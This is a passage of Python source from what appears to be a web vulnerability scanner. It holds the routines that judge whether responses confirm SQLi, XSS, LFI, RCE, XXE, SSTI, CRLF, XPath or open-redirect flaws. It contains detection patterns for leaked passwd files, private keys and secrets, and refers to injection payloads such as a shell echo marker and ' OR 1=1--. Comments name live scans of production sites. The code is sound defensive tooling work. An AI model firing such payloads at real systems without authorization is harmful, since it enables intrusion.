                    pass
            
    # Success signals that indicate a forged state-changing action executed.
    _CSRF_SUCCESS_SIGNALS = (
        r'success', r'updated', r'changed', r'deleted', r'created',
        r'saved', r'complete', r'confirmed',
    )
    # Error signals that mean CSRF protection rejected the request.
    _CSRF_ERROR_SIGNALS = (
        r'csrf.*fail', r'csrf.*invalid', r'csrf.*miss', r'token.*invalid',
        r'token.*miss', r'token.*require', r'invalid.*token', r'security.*token',
        r'forbidden', r'not.*authorized',
    )

    @staticmethod
    def _csrf_response_confirms(method, status_code, response_text,
                                baseline_response=None, payload=None) -> bool:
        """Confirm CSRF only with real evidence a forged action succeeded.

        CSRF is a property of STATE-CHANGING requests: a safe method (GET/HEAD)
        merely re-rendering a page is not a forged action, and page size is not
        proof. Requires a state-changing method, a 200, no CSRF-rejection
        message, and an explicit success signal in the body that is NOT also
        present in the baseline.

        Issue #86: `_CSRF_SUCCESS_SIGNALS` are English words (updated/complete/
        confirmed/…) that ambient on any CMS/e-commerce homepage i18n text.
        Without a baseline-differential, every POST that renders the homepage
        would self-confirm — even an empty payload. The ``baseline_response``
        kwarg (optional for back-compat) and the ``payload`` gate close that
        gap.
        """
        if str(method).upper() in ('GET', 'HEAD', 'OPTIONS'):
            return False
        if status_code != 200:
            return False
        # An empty/whitespace payload cannot forge a state-changing action.
        if payload is not None and not str(payload).strip():
            return False
        text = (response_text or '').lower()
        if any(re.search(err, text) for err in SmartCrawler._CSRF_ERROR_SIGNALS):
            return False
        base_text = (baseline_response or '').lower()
        # A success signal is evidence only if it appears in the response AND
        # NOT in the baseline — ambient i18n strings on the homepage don't count.
        for sig in SmartCrawler._CSRF_SUCCESS_SIGNALS:
            if re.search(sig, text):
                if base_text and re.search(sig, base_text):
                    continue  # ambient string, not evidence
                return True
        return False

    # Specific database-output tokens that indicate a UNION/SELECT payload
    # actually extracted data. Deliberately NO generic version regex like
    # \d+\.\d+\.\d+ — that matched any jQuery/Bootstrap version already on the
    # page and produced phantom CRITICAL SQLi on every form.
    _SQLI_UNION_OUTPUT = (
        r'root@localhost', r'mysql\.user', r'information_schema', r'@@version',
        r'@@datadir', r'PostgreSQL\s+\d+\.\d+', r'Microsoft SQL Server',
        r'SQLite\s+\d+\.\d+', r'pg_catalog', r'sys\.databases',
    )

    @staticmethod
    def _sqli_union_output_confirms(payload, response_text, baseline_text=None):
        """Confirm UNION-based SQLi only on NEW database output.

        A UNION/SELECT payload confirms injection when it makes DB-specific
        output appear that was NOT in the baseline. Mere reflection of the
        payload, or a version string that was already on the page, is not
        evidence — those were the two live false-positive sources.
        """
        up = str(payload).upper()
        if 'UNION' not in up and 'SELECT' not in up:
            return False
        base = baseline_text or ''
        for indicator in SmartCrawler._SQLI_UNION_OUTPUT:
            if re.search(indicator, response_text, re.I) and not re.search(indicator, base, re.I):
                return True
        return False

    def analyze_response_for_vulnerability(self, response, payload, vuln_type, bypass,
                                          baseline_response=None, response_time=0,
                                          baseline_response_time=0.0):
        """
        Enhanced response analysis with intelligent verification and false positive reduction.

        Uses VulnerabilityVerifier for accurate detection with:
        - Type-specific verification (XSS, SQLi, LFI, RCE, SSTI, XXE)
        - Pattern learning from successful detections
        - Evidence-based confidence scoring
        - False positive prevention
        """
        status_code = response.status_code
        response_text = response.text if response.text else ""
        response_text_lower = response_text.lower()
        payload_lower = payload.lower()

        # Controllo risposte vuote (solo veramente vuote, non pagine piccole)
        if len(response_text) < 10:
            return False

        # Un blocco WAF/forbidden NON è MAI una conferma: 403/406/429 = la
        # richiesta è stata bloccata, il payload NON è stato eseguito. Ritorna
        # non-confermato → (a) niente FP (la euristica legacy "diversa dal
        # baseline" non può scambiare la pagina-blocco per vuln — FP live su
        # IKEA: ' OR 1=1-- → 403 segnalato SQLI CRITICAL), e (b) il chiamante
        # entra nel ramo on-demand evasion (#49) per tentare il bypass del WAF.
        # 500/503 esclusi di proposito: restano per il blind SQLi legittimo.
        if status_code in (403, 406, 429):
            return False

        # ========== USE INTELLIGENT VERIFIER AS GATE + BOOST ==========
        # 1) Se il verifier CONFERMA con alta confidenza → return True subito.
        # 2) Se il verifier NEGA E ha VISTO la riflessione del payload
        #    (``payload_reflected=True`` + ``is_vulnerable=False``) → la
        #    riflessione è stata osservata e giudicata INERTE (encoded,
        #    RCDATA, JS-string, context non-DOM, ecc.). In questo caso la
        #    legacy "payload riflesso + risposta diversa dal baseline"
        #    sarebbe un FP garantito (vedi PR #95 / i 26 FP di prontoimprese
        #    post-5.18.3): corto-circuito a False.
        # 3) Verifier NEGA e NON ha visto riflessione → legacy libera di
        #    tentare le sue tecniche (blind content-based, timing è fuori
        #    scope di questa funzione).
        # Opt-out: ``self.legacy_trusts_reflection = True`` (flag CLI
        # ``--legacy-trusts-reflection``) disabilita il gate per debug.
        result = None
        if self.vuln_verifier:
            result = self.vuln_verifier.verify(
                vuln_type=vuln_type,
                payload=payload,
                response_text=response_text,
                response_code=status_code,
                baseline_response=baseline_response,
                response_time=response_time,
                target=self.target_url,
                baseline_response_time=baseline_response_time,
            )

            if result.is_vulnerable and result.confidence >= 40:
                if self.verbose:
                    print(f"      ✓ Verified by VulnerabilityVerifier (confidence: {result.confidence}%)")
                    for ev in result.evidence[:3]:
                        print(f"        → {ev}")
                return True

            # GATE (issue #95): la riflessione c'è ed è stata valutata inerte
            # dal verifier → il legacy non deve ri-upgradare.
            legacy_trusts = getattr(self, 'legacy_trusts_reflection', False)
            if result.payload_reflected and not legacy_trusts:
                if self.verbose:
                    print(f"      🧯 [verifier-gated] {vuln_type.upper()}: "
                          f"payload reflected but inert "
                          f"(method={result.verification_method}). "
                          f"Legacy fallback suppressed to prevent FP.")
                    # Issue #103: show the escape-hatch hint on first hit of
                    # the gate per-run, then stay silent to avoid spam.
                    if not getattr(self, '_verifier_gate_hint_shown', False):
                        print(f"         → If you believe this IS a real "
                              f"vulnerability, re-run with "
                              f"--legacy-trusts-reflection to bypass the gate.")
                        self._verifier_gate_hint_shown = True
                logger.info(
                    f"[verifier-gated] type={vuln_type} payload={payload[:40]!r} "
                    f"method={result.verification_method}: reflection is inert, "
                    f"legacy confirmation suppressed"
                )
                return False
            # Low confidence / no reflection: NON bloccare, prosegui con legacy.

        # ========== LEGACY DETECTION (fallback) ==========
        # First check: is payload even in response?
        payload_in_response = payload_lower in response_text_lower or payload in response_text

        if not payload_in_response:
            # Special case for blind/content-based vulnerabilities
            # SQLi, LFI, RCE non richiedono che il payload sia riflesso
            if vuln_type in ['sqli', 'lfi', 'rce']:
                # Issue #76: the old branch returned True for ANY 500/503
                # SQLi probe whose body did not contain the words
                # 404/403/not found/forbidden/unauthorized — any Mongo/NoSQL/
                # cast error on a quote became a phantom SQLi CRITICAL. A bare
                # 500/503 is NOT confirmation (same discipline the sibling
                # comment below ~9179 already applied to xxe/ssti). Real SQLi
                # error-based findings surface through the SQLi-specific
                # branches further down (DBMS marker strings, baseline-gated).
                # Per LFI/RCE/SQLi: continua con vulnerability-specific detection
                pass
            elif vuln_type == 'xss':
                # XSS: payload not reflected literally, but check if dangerous
                # patterns from our payload exist unescaped in the response.
                # The payload may have been slightly transformed (whitespace, case)
                # but the dangerous construct could still be present.
                # Fall through to dangerous_patterns check below instead of returning False.
                pass
            elif vuln_type in ['crlf', 'xpath', 'nosqli', 'ldapi', 'open_redirect', 'ssrf', 'xxe', 'ssti']:
                # These types never require literal payload reflection:
                # - crlf/open_redirect: evidence is in response headers or JS/meta redirects
                # - xpath/nosqli/ldapi: evidence is in error messages or behavioral diff
                # - ssrf: evidence is internal IP/cloud metadata content in response body
                # - xxe: evidence is disclosed file content / a parser error (a 200
                #   with /etc/passwd but no reflected DOCTYPE must still be caught)
                # - ssti: a real evaluation REPLACES the expression with its result
                #   (e.g. 49163*49163 -> 2417000569), so the payload is gone from
                #   the body — the math checks below must still run.
                # NB: a bare HTTP 500/503 is NOT confirmation for xxe/ssti — an
                # injected quote/brace can error the backend (e.g. a SQL 500)
                # without any template/XML processing. Live FP (Juice Shop):
                # {{7*'7'}} broke the SQL query -> 500 SQLITE_ERROR -> phantom
                # SSTI CRITICAL. Only the evidence-based branches below confirm.
                pass
            else:
                # Per altri tipi, se payload non riflesso → probabilmente non vulnerabile
                return False

        # Se il payload è nella risposta, verifica che non sia in un contesto "safe"
        # (commenti HTML, JavaScript, codice escaped, etc.)
        if payload_in_response and self._is_payload_in_safe_context(response_text, payload):
            # Solo per XSS - per SQLi/LFI/RCE il payload potrebbe essere in un commento
            # ma l'effetto è comunque rilevabile
            if vuln_type == 'xss':
                return False

        # ========== LEGACY VULNERABILITY-SPECIFIC DETECTION ==========
        # Eseguito SEMPRE come fallback, anche se il verifier non ha confermato.
        # Il verifier è un boost, non un gate.
        if vuln_type == 'xss':
            # Controlli più stringenti per XSS per ridurre falsi positivi

            # 1. Verifica se i pattern pericolosi sono preservati (non escaped)
            dangerous_patterns = [
                (r'<script[^>]*>', r'&lt;script'),
                (r'javascript:', r'javascript&#58;|javascript%3A'),
                (r'on\w+\s*=', r'on\w+\s*&#61;'),
                (r'<img[^>]*>', r'&lt;img'),
                (r'<svg[^>]*>', r'&lt;svg'),
                (r'<iframe[^>]*>', r'&lt;iframe'),
                (r'<object[^>]*>', r'&lt;object'),
                (r'<embed[^>]*>', r'&lt;embed'),
            ]

            for pattern, escaped_pattern in dangerous_patterns:
                if re.search(pattern, payload, re.I):
                    # Check if pattern exists unescaped in response
                    resp_matches = list(re.finditer(pattern, response_text, re.I))

                    # A dangerous pattern (`on\w+=`, `<script>`, `javascript:`)
                    # only confirms XSS if the payload caused a NEW occurrence
                    # in the body. Blazor / React / Angular SPAs carry dozens
                    # of legitimate `onload=` / `onclick=` in framework script
                    # tags — matching those as XSS produced phantom MEDIUM
                    # findings on every SPA login page (seen live:
                    # crs-qta.trenord.it/accesso, a Blazor app). Also catches
                    # the case where the payload is reflected URL-encoded
                    # (`%22%3E%3Cinput%20onfocus=...`): the literal reflection
                    # check passes but the dangerous construct is inert text.
                    if baseline_response:
                        baseline_match_count = len(re.findall(pattern, baseline_response, re.I))
                        if len(resp_matches) <= baseline_match_count:
                            continue  # No new matches → not our injection
                    elif not payload_in_response:
                        # No baseline AND payload not literally reflected: we
                        # cannot distinguish our injection from pre-existing
                        # framework code. Skip to avoid the SPA FP class.
                        continue

                    for match in resp_matches:
                        # Verifica che il match sia effettivamente dal nostro payload
                        # e non da altri script legittimi nella pagina
                        context_start = max(0, match.start() - 100)
                        context_end = min(len(response_text), match.end() + 100)
                        context = response_text[context_start:context_end]

                        # Event handlers (on\w+=) and the javascript: scheme are
                        # ONLY dangerous inside a LIVE (unescaped) tag. As bare
                        # text — e.g. an HTML-escaped "&lt;img ... onerror=...&gt;"
                        # produced by a correct escapeHtml endpoint — they never
                        # execute. HTML-escaping does not touch "=" or "onerror",
                        # so the raw-substring match alone was a false-positive
                        # source on the escape/* endpoints. Require a real tag.
                        if pattern in (r'javascript:', r'on\w+\s*='):
                            if not self._match_in_live_tag(response_text, match.start()):
                                continue

                        # Se il pattern matched non è in un commento, CDATA, o escaped
                        if not re.search(r'<!--.*?' + pattern + r'.*?-->', context, re.I | re.S):
                            if not re.search(r'<!\[CDATA\[.*?' + pattern + r'.*?\]\]>', context, re.I | re.S):
                                if not re.search(escaped_pattern, context, re.I):
                                    return True
        
        elif vuln_type == 'sqli':
            # ========== ENHANCED SQL INJECTION DETECTION ==========
            # Ora rileva: Error-based, UNION-based, Content-based, Blind

            # 1. ERROR-BASED: cerca messaggi di errore SQL
            for pattern in self.sqli_patterns:
                match = pattern.search(response_text)
                if match:
                    # Errore SQL trovato - conferma vulnerabilità
                    return True

            # 2. UNION-BASED: confirm only on NEW database output vs baseline.
            #    (The old inline check used a generic \d+\.\d+\.\d+ version regex
            #    that matched jQuery/Bootstrap versions already on the page.)
            if self._sqli_union_output_confirms(payload, response_text, baseline_response):
                return True

            # 3. CONTENT-BASED and 4. TIME-BASED blind are handled by the native
            #    boolean/timing SQLi detectors in PHASE 3 (they own the baseline
            #    diff and the timing measurement).
            #
            # 5. Reflecting the SQL payload back into the page is NOT treated as
            #    confirmation: echoing input is not SQL execution, and it was the
            #    dominant false-positive source (CRITICAL SQLi on every form).
        
        elif vuln_type == 'lfi':
            # LFI confirmation: the SERVER must have disclosed real file content
            # or emitted a file-operation error CAUSED by our path. Same
            # discipline as XXE/SSTI above — match on the reflection-stripped
            # body (so an echoed payload can't confirm itself) and gate
            # NEW-vs-baseline (so markers already on the page don't confirm).
            #
            # The old list confirmed on loose tokens that occur in normal pages
            # (`<?php`, `<%`, `DocumentRoot`, `Warning.*include`, ...). Live FP:
            # www.ikea.com homepage contains "Warning ... include" → phantom
            # HIGH LFI. Those are dropped; the PHP warnings are tightened to the
            # real `Warning: include(...)` shape and still baseline-gated.
            lfi_probe = _strip_reflection(response_text, payload)

            lfi_indicators = [
                # /etc/passwd — full colon-structured line (uid:gid:...:home)
                (r'root:[^:\n]*:0:0:[^:\n]*:/', '/etc/passwd content'),
                (r'daemon:[\w\*!]:1:1:', '/etc/passwd content'),
                # Windows boot.ini / win.ini
                (r'\[boot\s*loader\]', 'boot.ini content'),
                (r'multi\(0\)disk\(0\)', 'boot.ini content'),
                (r'\[fonts\]', 'win.ini content'),
                (r'\[extensions\]', 'win.ini content'),
                # Private keys
                (r'-----BEGIN (?:RSA|DSA|EC|OPENSSH) PRIVATE KEY-----', 'private key leaked'),
                # /proc/version Linux banner
                (r'Linux version \d+\.\d+', '/proc/version content'),
                # .env secrets
                (r'\b[A-Z_]*DB_PASSWORD\s*=', '.env content'),
                # PHP file-operation errors CAUSED by the injected path
                (r'Warning:\s*(?:include|require|file_get_contents|fopen|readfile)(?:_once)?\(', 'PHP file-op warning'),
                (r'failed to open stream:', 'PHP include path disclosure'),
                (r'Failed opening .* for inclusion', 'PHP include failure'),
                (r'java\.io\.FileNotFoundException', 'Java file not found'),
            ]

            for pattern, _description in lfi_indicators:
                if re.search(pattern, lfi_probe, re.I | re.M):
                    if baseline_response and re.search(pattern, baseline_response, re.I | re.M):
                        continue  # already present on the page — not caused by us
                    return True

        elif vuln_type == 'rce':
            # RCE detection strategy:
            # 1. CAUSAL PROOF: echo markers with computed values (strongest evidence)
            # 2. HIGH-confidence: command output patterns that almost never appear in pages
            # 3. MEDIUM-confidence: patterns that CAN appear normally, require baseline diff
            # 4. TIME-BASED: response time anomalies for blind RCE

            # Check 1: CAUSAL PROOF via echo markers
            # If payload contains an echo marker with a computed expression,
            # check if the COMPUTED result appears in the response
            echo_marker_match = re.search(r'RCEMARKER(\d+)RCEMARKER', response_text)
            if echo_marker_match:
                # The marker appeared - this is almost certainly RCE
                # Verify it's not in baseline
                if not baseline_response or 'RCEMARKER' not in baseline_response:
                    return True

            # Also check for our math-based echo markers: echo $(expr A + B) = C
            # Payload format: ; echo XRCE$(expr 31337 + 7919)XRCE
            # Expected output: XRCE39256XRCE
            if 'XRCE39256XRCE' in response_text:
                if not baseline_response or 'XRCE39256XRCE' not in baseline_response:
                    return True

            # Check 2: HIGH-confidence indicators (almost never appear in normal pages)
            rce_high_confidence = [
                r'uid=\d+.*gid=\d+.*groups=',
                r'root:[\w\*\!]:0:0:',
                r'daemon:.*:1:1:',
                r'PID\s+TTY\s+TIME\s+CMD',
                r'UID\s+PID\s+PPID',
                r'^[d-][rwx-]{9}\s+\d+\s+\w+\s+\w+\s+\d+',
            ]

            for indicator in rce_high_confidence:
                resp_matches = re.findall(indicator, response_text, re.I | re.M)
                if resp_matches:
                    if baseline_response:
                        base_matches = re.findall(indicator, baseline_response, re.I | re.M)
                        if len(resp_matches) > len(base_matches):
                            return True  # New matches found beyond baseline
                    else:
                        return True  # No baseline, trust the match

            # Check 3: Error messages that suggest command injection attempt was parsed
            # "command not found" and "is not recognized" prove the shell tried to execute
            # our input as a command - this is RCE even if the command failed
            rce_error_indicators = [
                r'command not found',
                r'is not recognized as (?:an internal|the name)',
                # NB: a bare "not found$" was removed — it matched HTTP
                # "404 Not Found", so any RCE payload that merely 404'd confirmed
                # a phantom RCE. Keep only shell-specific "<shell>: ... not found".
                r'sh:\s*\d+:.*not found',
                r'bash:.*command not found',
                r'/bin/sh:.*not found',
                r'zsh:.*command not found',
            ]

            for indicator in rce_error_indicators:
                if re.search(indicator, response_text, re.I | re.M):
                    if baseline_response:
                        if not re.search(indicator, baseline_response, re.I | re.M):
                            return True
                    else:
                        return True

            # Check 4: Medium-confidence - only count if NEW compared to baseline
            rce_medium_confidence = [
                ('linux_version', r'Linux\s+\w+\s+\d+\.\d+'),
                ('windows', r'Microsoft\s+Windows'),
                ('volume', r'Volume\s+in\s+drive'),
                ('directory', r'Directory\s+of'),
                ('ping_output', r'\d+\s+bytes\s+from\s+[\d\.]+.*ttl=\d+'),
                ('icmp_seq', r'icmp_seq=\d+\s+ttl=\d+'),
            ]

            if baseline_response:
                new_findings = SemanticResponseDiffer.has_new_content(
                    baseline_response, response_text, rce_medium_confidence
                )
                if new_findings:
                    return True

            # Check 5: TIME-BASED blind RCE — bounded against the requested
            # sleep N (PR #176). The old rule ``response_time >= expected
            # * 0.8`` confirmed ``& sleep 1`` on any response >=0.8s (trivial)
            # and ``sleep 15`` via the HTTP retry artifact at ~10s. Live
            # vidaxl FP: 4 findings on /catalogsearch/result with response
            # length 410KB constant (Magento search ignored the payload).
            # The same bound the RCEVerifier already uses (#170) goes here.
            requested_delay = _parse_time_payload_duration(payload)
            if requested_delay is not None:
                confirmed, _reason = _time_based_confirms(
                    requested_delay, response_time
                )
                if confirmed:
                    return True
            elif response_time and response_time >= 4.0:
                # Unparseable time pattern (e.g. shell-substituted delay):
                # keep the legacy permissive check as last resort.
                sleep_patterns = [r'sleep\s+(\d+)', r'ping\s+-c\s+(\d+)', r'timeout\s+(\d+)']
                for sp in sleep_patterns:
                    match = re.search(sp, payload, re.I)
                    if match:
                        expected_delay = int(match.group(1))
                        if response_time >= expected_delay * 0.8:
                            return True
        
        elif vuln_type == 'xxe':
            # ========== XXE DETECTION ==========
            # XXE è vulnerabile se:
            # 1. File content appare nel response (/etc/passwd, win.ini)
            # 2. SSRF success (AWS metadata, internal IPs)
            # 3. XML parsing errors che rivelano structure

            # Prove the SERVER disclosed file content / emitted a parser error.
            # Match on the reflection-stripped body so the echoed DOCTYPE/SYSTEM
            # payload cannot confirm itself (the live demo.testfire.net FP:
            # "DOCTYPE.*entity" / "External entity" matched the reflected input),
            # and gate NEW-vs-baseline. AWS ids are tightened to their real
            # hex-id shape — the old "i-[a-z0-9]+" matched words like "i-am".
            xxe_probe = _strip_reflection(response_text, payload)

            xxe_indicators = [
                # Linux files
                (r'root:[\w\*!]:0:0:', 'File content: /etc/passwd'),
                (r'daemon:[\w\*!]:1:1:', 'File content: /etc/passwd'),
                (r'nobody:[\w\*!]:\d+:', 'File content: /etc/passwd'),

                # Windows files
                (r'\[fonts\]', 'File content: win.ini'),
                (r'\[extensions\]', 'File content: win.ini'),
                (r'\[mci extensions\]', 'File content: win.ini'),

                # PHP source (base64)
                (r'PD9waHA', 'PHP source (base64): <?php'),
                (r'PCFET0NUWVBF', 'HTML source (base64): <!DOCTYPE'),

                # AWS metadata (SSRF via XXE) — real instance/AMI id shapes only
                (r'\bami-[0-9a-f]{8,17}\b', 'AWS AMI id leaked'),
                (r'\bi-[0-9a-f]{8,17}\b', 'AWS instance id leaked'),

                # XML parser error messages emitted by the SERVER
                (r'java\.io\.FileNotFoundException', 'Java file not found'),
                (r'org\.xml\.sax\.SAXParseException', 'SAX parse exception'),
                (r'XMLSyntaxError', 'libxml parse error'),
                (r'failed to load external entity', 'external entity load error'),

                # Test string
                (r'XXE_TEST_STRING', 'XXE entity processed'),
            ]

            for pattern, description in xxe_indicators:
                if re.search(pattern, xxe_probe, re.I | re.M):
                    if baseline_response and re.search(pattern, baseline_response, re.I | re.M):
                        continue  # already present on the page
                    return True

        elif vuln_type == 'ssti':
            # ========== SSTI DETECTION (Enhanced with Causal Verification) ==========
            # Theory: SSTI is confirmed when the template engine EVALUATES our expression.
            # The key insight is that we need to prove COMPUTATION happened, not just
            # that a number appears in the response.

            # Check 1: UNIQUE expression evaluation (strongest - causal proof)
            # 49163*49163 = 2417000569 - this number will NEVER appear naturally
            unique_checks = [
                ('49163*49163', '2417000569'),
            ]
            for operation, result in unique_checks:
                if operation in payload and result in response_text:
                    # No baseline check needed - 2417000569 is unique enough
                    return True

            # Check 2: Common math evaluation WITH baseline verification
            # '49', '14', '64', '81' are common numbers, so we MUST verify
            # they don't appear in the baseline response
            math_checks = [
                ('7*7', '49'),
                ('7+7', '14'),
                ('8*8', '64'),
                ('9*9', '81'),
            ]

            for operation, result in math_checks:
                if operation in payload and result in response_text:
                    # CRITICAL: Verify result is NEW (not in baseline)
                    if baseline_response and result in baseline_response:
                        continue  # Result was already in the page - not SSTI

                    if not baseline_response:
                        # No baseline available - check if payload was NOT reflected
                        # (if template evaluated, original expression should be replaced by result)
                        if payload not in response_text:
                            return True
                        # Payload IS reflected AND result found - could be coincidence
                        # Require proximity check
                        continue

                    # Result is NEW (not in baseline) - confirmed
                    return True

            # Matches below look for engine-emitted text that the PAYLOAD itself
            # can contain (freemarker/velocity/smarty literals, __mro__ gadgets),
            # so they must run on the reflection-stripped body — otherwise the
            # app merely echoing the payload self-confirms SSTI. This was the
            # live demo.testfire.net FP (a Java app): payloads like
            # ${"freemarker.template.utility..."} and $smarty.config were
            # reflected and matched below.
            ssti_probe = _strip_reflection(response_text, payload)
            ssti_probe_lower = ssti_probe.lower()

            # (An engine NAME appearing in the body is NOT proof of SSTI: the
            #  word may be reflected from our payload, or simply mentioned on a
            #  page. A genuine engine/version disclosure — e.g. Smarty's
            #  {$smarty.version} -> "Smarty-3.x" — is confirmed causally by the
            #  verifier, not by a bare substring match, so there is no legacy
            #  "engine disclosure" check here.)

            # Check 3: Template syntax errors (prove engine is processing our input)
            template_errors = [
                r'TemplateSyntaxError',
                r'jinja2\.exceptions',
                r'Smarty\s+Error',
                r'DotLiquid\s+Error',
                r'freemarker\.template',
                r'velocity\.exception',
                r'UndefinedError',
                r'TemplateNotFound',
            ]

            for error in template_errors:
                if re.search(error, ssti_probe, re.I):
                    # Verify error is NEW (not from baseline)
                    if baseline_response and re.search(error, baseline_response, re.I):
                        continue
                    return True

            # Check 4: Object/Class disclosure (Jinja2 exploitation)
            # NOTE: match AND baseline check must use the SAME indicator set.
            # Previously only __mro__/__subclasses__ were checked against the
            # baseline, so a payload like ${self.__globals__[...]} whose
            # reflection survived the strip step self-confirmed on any page.
            # Seen live: careers.trenord.it/account/login flagged CRITICAL SSTI.
            class_indicators = ['__mro__', '__subclasses__', '__globals__',
                                '__builtins__', 'object at 0x', '<class ']
            matched_indicators = [ind for ind in class_indicators
                                  if ind in ssti_probe_lower]
            if matched_indicators:
                baseline_text = baseline_response.lower() if isinstance(baseline_response, str) else ''
                # The matched indicator must also NOT appear in the payload
                # itself: if ssti_probe still contains the indicator because
                # the strip step missed an encoding variant, this is a FP.
                payload_lower = (payload or '').lower()
                survivors = [ind for ind in matched_indicators
                             if ind not in payload_lower
                             and ind not in baseline_text]
                if survivors:
                    return True

            # Check 5: Command execution output (if the SSTI payload carried an
            # RCE gadget). Run on the reflection-stripped body and require the
            # indicator to be NEW vs baseline — the trigger words (exec/system/
            # runtime) also appear INSIDE the payloads, so a reflected payload
            # must not be allowed to satisfy this on its own.
            if any(cmd in payload.lower() for cmd in ['exec', 'system', 'popen', 'runtime', 'getruntime']):
                rce_indicators = [
                    r'uid=\d+',
                    r'gid=\d+',
                    r'root:.*:0:0:',
                    r'win32|windows',
                ]
                for pattern in rce_indicators:
                    if re.search(pattern, ssti_probe, re.I):
                        if baseline_response and re.search(pattern, baseline_response, re.I):
                            continue
                        return True

        elif vuln_type == 'crlf':
            # ========== CRLF INJECTION DETECTION ==========
            # CRLF è vulnerabile se:
            # 1. Header injected appare nella risposta HTTP
            # 2. Cookie injected appare nei Set-Cookie headers
            # 3. Location header manipolato

            # Check response headers
            response_headers = dict(response.headers) if hasattr(response, 'headers') else {}
            response_headers_lower = {k.lower(): v.lower() for k, v in response_headers.items()}

            # Check 1: Injected header presente
            crlf_indicators = [
                ('x-injected-header', 'Custom header injection'),
                ('x-crlf', 'CRLF header injection'),
            ]

            for header_name, description in crlf_indicators:
                if header_name in response_headers_lower:
                    return True

            # Check 2: Cookie injection
            if 'set-cookie' in response_headers_lower:
                cookies = response_headers_lower.get('set-cookie', '')
                if 'crlf=injected' in cookies or 'test=crlf' in cookies:
                    return True

            # Check 3: Location header manipulation
            if 'location' in response_headers_lower:
                location = response_headers_lower['location']
                if re.search(r'(?:^|[/@.])evil\.com(?:[/:]|$)', location) or 'attacker' in location:
                    return True

            # Check 4: Response splitting (double CRLF in payload, injected header appears)
            # NOTE: We do NOT check for our HTML in the response body, because on pages
            # that store/reflect input (like guestbooks), the HTML content from our payload
            # will appear in the body as stored content, not as response splitting.
            # True CRLF response splitting injects into HTTP headers, not the body.
            if '%0d%0a%0d%0a' in payload.lower() or '\\r\\n\\r\\n' in payload:
                # Only confirm if we see evidence of header injection (e.g. our injected
                # content appears BEFORE the real HTML body in raw response, or a new
                # Content-Type header appeared). Since we can't access raw response easily,
                # check for injected Set-Cookie or other headers.
                if 'x-injected' in response_headers_lower or 'set-cookie' in response_headers_lower:
                    cookies = response_headers_lower.get('set-cookie', '')
                    if 'crlf' in cookies or 'injected' in cookies:
                        return True

        elif vuln_type == 'xpath':
            # ========== XPATH INJECTION DETECTION ==========
            # XPath è vulnerabile se:
            # 1. Errori XPath nel response
            # 2. Boolean bypass successful (authentication bypass)
            # 3. Data extraction (XML nodes in response)

            # Check 1: XPath syntax errors
            xpath_errors = [
                r'xpath.*error',
                r'xpath.*syntax',
                r'invalid.*xpath',
                r'xmlexception',
                r'org\.apache\.xpath',
                r'javax\.xml\.xpath',
                r'XPathException',
                r'SimpleXMLElement',
                r'DOMXPath',
                r'XPath.*Exception',
            ]

            xpath_probe = _strip_reflection(response_text, payload)
            for error in xpath_errors:
                if re.search(error, xpath_probe, re.I):
                    if baseline_response and re.search(error, baseline_response, re.I):
                        continue
                    return True

            # Check 2: Authentication bypass (boolean-based) — baseline-gated.
            if "or '1'='1" in payload.lower() or 'or 1=1' in payload.lower():
                # Auth-specific markers only. The old loose words (welcome/
                # dashboard/profile/logout) were the FP source removed from SQLi
                # and LDAP auth-bypass: a page with a "logout" link or "welcome"
                # is not an XPath auth bypass. A JWT / "authentication" object /
                # roles array / session cookie cannot be faked by reflection.
                success_indicators = [
                    r'"authentication"', r'"token"\s*:', r'\beyj[a-z0-9_-]{10,}\.',
                    r'"success"\s*:\s*true', r'"roles?"\s*:\s*\[',
                    r'set-cookie:[^\n]*(session|auth|jwt|token)',
                ]

                if any(re.search(ind, response_text_lower) for ind in success_indicators):
                    if baseline_response:
                        baseline_lower = baseline_response.lower() if isinstance(baseline_response, str) else ''
                        if not any(re.search(ind, baseline_lower) for ind in success_indicators):
                            return True
                    else:
                        return True

            # Check 3: Data extraction — only SPECIFIC sensitive XML nodes that
            # are NEW vs baseline (reflection-stripped). The old code also
            # matched a generic ``<tag>text</tag>`` (i.e. any HTML element) and,
            # worse, a Check 4 that returned True whenever the response was >50
            # bytes different from baseline — both flagged every dynamic page as
            # XPath (the live XPATH false positives on demo.testfire.net).
            if '|' in payload or '//' in payload:
                xml_node_patterns = [
                    r'<user>.*?</user>',
                    r'<password>.*?</password>',
                    r'<email>.*?</email>',
                ]
                for pattern in xml_node_patterns:
                    matches = re.findall(pattern, xpath_probe, re.I | re.S)
                    if not matches:
                        continue
                    baseline_str = baseline_response if isinstance(baseline_response, str) else ''
                    baseline_matches = re.findall(pattern, baseline_str, re.I | re.S)
                    if len(matches) > len(baseline_matches):
                        return True

        elif vuln_type == 'open_redirect':
            # ========== OPEN REDIRECT DETECTION ==========
            # Evidence is in:
            # 1. Location header pointing to attacker domain (301/302/307)
            # 2. Meta-refresh tag targeting attacker domain
            # 3. JavaScript window.location / location.href redirect

            # Check 1: HTTP redirect to external domain
            if status_code in [301, 302, 303, 307, 308]:
                response_headers = dict(response.headers) if hasattr(response, 'headers') else {}
                location = response_headers.get('Location', response_headers.get('location', ''))
                if location:
                    # Extract domain from payload to verify it's OUR redirect, not a normal one
                    domain_match = re.search(r'https?://([^/\s:]+)', payload, re.I) or \
                                   re.search(r'//([^/\s:]+)', payload, re.I)
                    if domain_match:
                        payload_domain = domain_match.group(1).lower()
                        if payload_domain in location.lower():
                            return True
                    # Also check common canary domains in payloads
                    if any(d in location.lower() for d in ['orcanary.example', 'evil.com', 'attacker.com', 'example.com']):
                        return True

            # Check 2: Meta-refresh to our payload's domain
            meta_refresh = re.search(
                r'<meta[^>]*http-equiv=["\']?refresh["\']?[^>]*content=["\']?\d+;\s*url=([^"\'>\s]+)',
                response_text, re.I
            )
            if meta_refresh:
                redirect_url = meta_refresh.group(1).lower()
                domain_match = re.search(r'https?://([^/\s:]+)', payload, re.I) or \
                               re.search(r'//([^/\s:]+)', payload, re.I)
                if domain_match and domain_match.group(1).lower() in redirect_url:
                    return True
                if any(d in redirect_url for d in ['orcanary.example', 'evil.com', 'attacker.com', 'example.com']):
                    return True

            # Check 3: JavaScript redirect to external domain
            js_redirect_patterns = [
                re.compile(r'window\.location\s*=\s*["\']https?://(?!localhost)([^"\']+)["\']', re.I),
                re.compile(r'location\.href\s*=\s*["\']https?://(?!localhost)([^"\']+)["\']', re.I),
                re.compile(r'location\.replace\s*\(\s*["\']https?://(?!localhost)([^"\']+)["\']', re.I),
            ]
            for pattern in js_redirect_patterns:
                match = pattern.search(response_text)
                if match:
                    redirect_target = match.group(0)
                    # Require the PAYLOAD's domain to be the actual JS-redirect
